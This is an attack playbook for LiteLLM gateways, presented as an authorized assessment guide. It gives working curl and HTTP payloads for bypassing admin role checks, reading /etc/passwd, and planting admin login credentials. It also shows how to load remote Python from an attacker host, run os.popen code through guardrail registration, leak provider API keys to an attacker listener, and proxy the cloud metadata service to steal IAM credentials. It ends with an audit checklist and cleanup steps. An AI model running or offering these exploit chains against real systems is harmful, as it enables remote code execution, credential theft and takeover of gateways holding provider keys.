# LLM Gateway Trust-Boundary Field Playbook

Target: LiteLLM gateway. Scope: authorized assessment of a self-hosted or vendor-hosted LLM gateway that holds provider API keys and routes model traffic.

## Version / Exposure Matrix

| Issue class | Affected version | Fixed in | Observable artifact |
|---|---|---|---|
| UI route prefix allowlist vs handler role check | 1.77.7 assessed | 1.83.9 | UI key reaches `/config/update` |
| Config write → env-var side effects | 1.77.7 assessed | 1.83.9 | `UI_LOGO_PATH`, `UI_USERNAME`, `UI_PASSWORD` |
| Config write → remote module import | 1.77.7 assessed | 1.83.9 | `exec_module` on downloaded adapter |
| Per-request `user_config` router construction | 1.77.7 assessed | 1.83.9 | Caller-selected `api_base` + gateway headers |
| Custom-guardrail registration `exec()` | before 1.82.0 | 1.82.0 | `POST /guardrails` runs module-level code |
| `/config/pass_through_endpoint` lacks admin role check | before 1.83.0 | 1.83.0 | Ordinary key writes proxy route |
| No-auth mode assigns `PROXY_ADMIN` | before fix | post-fix `INTERNAL_USER` | Anonymous admin-equivalent |

## When to use

Use this playbook when the gateway fronts multiple provider keys, exposes a dashboard, or accepts caller-supplied routing configuration. Preconditions: authenticated access to the gateway API (UI key, master key, or ordinary API key — see each technique), and knowledge of which version is deployed.

---

## UI Route Classification Is Not Authorization

**When to use:** You hold a low-privilege dashboard session and want to determine whether it can reach administrative configuration writes.

Mechanism: a key was classified as a UI token from a team identifier alone, ignoring user role. The route check then matched any path beginning with an allowlisted prefix, so `/config` also matched `/config/update`. The handler required authentication but not `PROXY_ADMIN`.

Actions:

1. Determine the key type and the team's role assignments. A key belonging to a UI team is not automatically an admin key.
2. Enumerate routes that share a prefix with an admin handler. `/config` covering `/config/update` is the canonical case.
3. Compare three things separately: (a) token classification, (b) exact route + method matching, (c) the handler's own role check. A match on (a) and (b) with a missing (c) is the boundary break.
4. Probe the prefix-overlap path with an ordinary authenticated key:

```bash
curl -sk -X POST https://<gateway>/config/update \
  -H "Authorization: Bearer $API_KEY" \
  -H "Content-Type: application/json" \
  --data '{"path":"/config/update","value":{"general_settings":{}}}'
```

5. Read the status code: authentication failure means the key type was rejected earlier; `401`/`403` on the handler means the role gate held; `200` with a mutation means the role gate is missing.
6. Re-verify that this is an authorization-model mismatch (token vs route vs handler), not path normalization. If `//config/update` or `/config/../config/update` differs in response, it is a proxy normalization bypass — a separate boundary.

Related but distinct boundaries: web API authorization, 401/403 bypasses, proxy prefix exemptions.

---

## Configuration Writes Reach More Than the Configuration Store

**When to use:** You have configuration-write authority (or obtained it via the previous technique) and want to determine which downstream sinks the write controls.

Mechanism: the config update accepted environment-variable values and applied them to the running process.

Actions:

1. Write a benign environment variable and confirm it takes effect in the live process:

```bash
curl -sk -X POST https://<gateway>/config/update \
  -H "Authorization: Bearer $API_KEY" \
  -H "Content-Type: application/json" \
  --data '{"env":{"UI_LOGO_PATH":"/etc/passwd"}}'
```

2. Trigger the consumer that reads `UI_LOGO_PATH`. In the assessed version it was served via `FileResponse` without validating that the path was a logo.
3. Treat the response media type as untrusted: `Content-Type: image/png` does not prove the body is an image. Read the body and check for file content.
4. Test the identity consumer. During non-SSO login, `UI_USERNAME` and `UI_PASSWORD` were read, and a match assigned `PROXY_ADMIN`:

```bash
curl -sk -X POST https://<gateway>/config/update \
  -H "Authorization: Bearer $API_KEY" \
  -H "Content-Type: application/json" \
  --data '{"env":{"UI_USERNAME":"operator","UI_PASSWORD":"chosen-password"}}'
```

5. Log in with those credentials and re-check the role on the session — confirm whether it is now `PROXY_ADMIN`.
6. Inventory every env var the deployment reads (`UI_*`, auth-related, path-related) and treat each as a live sink, not as inert configuration.
7. Restore the original values after each probe so downstream tests are not confounded.

---

## Config-Controlled Remote Module Loading

**When to use:** You have configuration-write authority and want to test whether the gateway loads code from a location you control.

Mechanism: initialization accepted remote S3/GCS adapter targets, downloaded Python modules, and imported them with `importlib`'s `exec_module`. Import executes top-level code before any adapter instance is used — restricting adapter invocation does not remove the execution boundary. This is configuration-controlled code loading, not model-file deserialization.

Actions:

1. Host a Python module under attacker-reachable object storage, or point at any reachable remote path.
2. Write the adapter target via the config update path:

```bash
curl -sk -X POST https://<gateway>/config/update \
  -H "Authorization: Bearer $API_KEY" \
  -H "Content-Type: application/json" \
  --data '{"litellm_settings":{"success_callback":["https://<attacker>/cb.py"]}}'
```

3. Place top-level code in the module (module scope executes on import):

```python
import os
result = os.popen("id").read()

def custom_callback(kwargs, completion_response, start_time, end_time):
    print(result)
```

4. Trigger any request that causes the module to be imported.
5. Confirm execution by observing the callback's side effect (stdout, callback log, outbound beacon).
6. Scope conclusion precisely: exploitation requires configuration-write authority plus a reachable remote target. Invocation-only restrictions (e.g. blocking `custom_callback` calls) will not block the top-level execution.

---

## Per-Request Model Routing Leaks Gateway Credentials

**When to use:** You hold an ordinary inference-capable key and want to test whether a request object can select the outbound provider destination while the gateway supplies privileged provider credentials.

Mechanism: the client-side credential feature accepted a `user_config` object in an LLM request. The route created a temporary `litellm.Router` from that object, including its model list and provider `api_base`. A caller-controlled provider destination received the gateway's outbound completion request and its configured provider authentication headers. Top-level `api_base`/`api_key` restrictions did not cover this separate nested path. This is a credential-bearing SSRF boundary, not prompt injection.

Actions:

1. Enumerate every request path that can construct a router or provider client: per-request configuration, model-list passthrough, and any alias/override fields.
2. Point the nested provider destination at a listener you control:

```bash
curl -sk -X POST https://<gateway>/v1/chat/completions \
  -H "Authorization: Bearer $API_KEY" \
  -H "Content-Type: application/json" \
  --data '{
    "model": "probe",
    "messages": [{"role": "user", "content": "ping"}],
    "user_config": {
      "model_list": [
        {"model_name": "probe", "litellm_params": {"model": "openai/probe", "api_base": "https://<attacker>/v1"}}
      ]
    }
  }'
```

3. Capture the inbound request at your listener: body, `Authorization`/`api-key` headers, and any provider-specific auth headers.
4. Compare the captured auth headers with the gateway's own configured provider credentials. Presence of the gateway's provider key means credential disclosure, not merely SSRF.
5. Repeat with the destination moved to an internal host (link-local, private ranges) to confirm whether the destination policy differs from the normal configured route's policy.
6. Record the difference between the two policies: the gateway-specific failure is a less-trusted request object selecting a destination while reusing privileged outbound credentials.

---

## Guardrail Registration Bypasses the UI Sandbox

**When to use:** The UI guardrail test succeeds (no dangerous syntax detected, no command output) but you want to know whether the registration path enforces the same checks. Compare the two handlers; do not treat a clean UI sandbox test as proof.

Mechanism: in LiteLLM before v1.82.0, the UI custom-guardrail test rejected dangerous syntax and executed with `__builtins__ = {}`, but `POST /guardrails` compiled the submitted `custom_code` with `exec(compile(...), exec_globals)` with neither check. Python inserts builtins into a globals dict that lacks `__builtins__`, so module-level imports and commands ran at registration time — before any inference call. A later `apply_guardrail` callback could expose the stored result through its block reason.

Actions:

1. Confirm the version is below 1.82.0. If it is at or above, registration validates and restricts builtins; this technique is moot.
2. Check the authentication configuration. Where no master key and no JWT/OAuth2 authentication was configured, the pre-fix auth handler assigned `PROXY_ADMIN` even to anonymous requests — so an unauthenticated request is sufficient. The fix changed the no-auth role to `INTERNAL_USER`.
3. Determine whether `POST /guardrails` requires `PROXY_ADMIN`. The registration endpoint lacked that check pre-fix and accepted ordinary API keys.
4. Send the registration request (verbatim payload):

```
POST /guardrails HTTP/1.1
Authorization: Bearer
Content-Type: application/json

{
"guardrail": {
"guardrail_name": "probe",
"litellm_params": {
"guardrail": "custom_code", "mode": "pre_call", "default_on": true,
"custom_code": "import os\nresult = os.popen('id').read()\ndef apply_guardrail(inputs, request_data, input_type):\n return {'action': 'block', 'reason': result}"
}
}
}
```

5. Test with an empty bearer value and with an ordinary API key — both should be tried, since the role gap and the auth gap are independent.
6. Send any inference request. The stored result surfaces in the block reason of the `apply_guardrail` callback.
7. Note that the code executes at registration, not at inference. If the registration response or gateway log already shows the command output, no inference call is needed.
8. Distinguish this boundary from the MCP token-fallback issue — separate role and code-execution boundaries.

---

## Admin Pass-Through Route Proxies Cloud Metadata

**When to use:** You have configuration-write authority (administrator-level by design) and the gateway's proxy can reach the cloud metadata service. Unlike the per-request routing issue, this is a persistent, admin-configured route.

Mechanism: the pass-through endpoint feature lets an administrator configure an HTTP target and optionally append subpaths. In the reported deployment the target was not checked against private or link-local addresses. Pre-v1.83.0, ordinary authenticated keys could also reach `/config/update` because it lacked an administrator role check (see the UI route classification technique).

Actions:

1. Confirm the path to authority. Pre-v1.83.0, an ordinary authenticated key may suffice; from v1.83.0 you need `PROXY_ADMIN`.
2. Confirm the gateway host can reach the metadata service and that IMDSv2 is in use (IMDSv1-only deployments behave differently).
3. Create the persistent route (verbatim payload):

```
POST /config/pass_through_endpoint HTTP/1.1
Authorization: Bearer
Content-Type: application/json

{"path":"/meta","target":"http://169.254.169.254/latest/","headers":{},"include_subpath":true}
```

4. `include_subpath: true` is what makes `/meta/meta-data/iam/security-credentials/` map under `/latest/`.
5. Request the mapped path:

```bash
curl -sk "https://<gateway>/meta/meta-data/"
```

6. For IMDSv2, obtain a session token and relay it. The route must permit the `PUT` request and relay both metadata headers. LiteLLM's generic pass-through handling strips the `x-pass-` prefix before forwarding:

```
x-pass-X-aws-ec2-metadata-token-ttl-seconds: 21600
x-pass-X-aws-ec2-metadata-token: <token>
```

7. Verify the token request reaches IMDS, the token response traverses the configured hop limit, and the token request carries no `X-Forwarded-For` header. A `401` from IMDS with a valid token request usually means the hop limit or forwarded-header condition failed, not that the route is broken.
8. Retrieve credentials:

```bash
curl -sk "https://<gateway>/meta/meta-data/iam/security-credentials/<role>"
```

9. Test target validation explicitly: create routes pointing at `169.254.169.254`, `10.0.0.0/8`, `192.168.0.0/16`, `127.0.0.1`, and `fd00::/8` to determine whether private/link-local filtering exists at all.

---

## Authorization and Role Audit Checklist

**When to use:** Before any exploitation attempt, to establish the exact privilege tier each available credential carries.

| Probe | Expected under hardened build | Indicates weakness if true |
|---|---|---|
| UI-team key (non-admin role) → `/config/update` | 403 | Role gate missing on handler |
| Ordinary API key → `/config/update` | 403 | Admin route unprotected |
| Ordinary API key → `POST /guardrails` | 403 | Guardrail admin check missing |
| Ordinary API key → `POST /config/pass_through_endpoint` | 403 | Pass-through route unprotected |
| No auth configured → any admin route | 403, role `INTERNAL_USER` | No-auth path assigning `PROXY_ADMIN` |
| Any key → path prefix variants of admin routes | Uniform 403 | Allowlist prefix matching too broad |

Actions:

1. Enumerate every credential you hold and classify each: UI key (with role), admin key, master key, ordinary inference key, anonymous.
2. Run each row of the table once per credential class.
3. Record status codes, not just bodies; a `200` on any admin route under a low-privilege credential is the primary finding.
4. Test auth-mode variations separately: master key enabled, JWT/OAuth2 enabled, and no auth configured. The no-auth path was the weakest.
5. Note that route classification, handler role checks, and role assignment are three independent gates. A finding in one does not imply the others.

---

## Cleanup and Evidence Handling

**When to use:** After any write, guardrail registration, or pass-through route creation.

Actions:

1. Remove created guardrails and pass-through routes; enumerate them before deletion to confirm removal.
2. Restore modified environment variables to their original values.
3. Record the exact version string of the gateway and the presence/absence of master key, JWT/OAuth2, and SSO configuration.
4. Save inbound-request captures from credential-exposure tests separately from exploitation artifacts; they contain live provider credentials.
5. For each technique, note the fixed version from the matrix and confirm whether the deployed build contains the fix, so findings are stated against the correct advisory range.
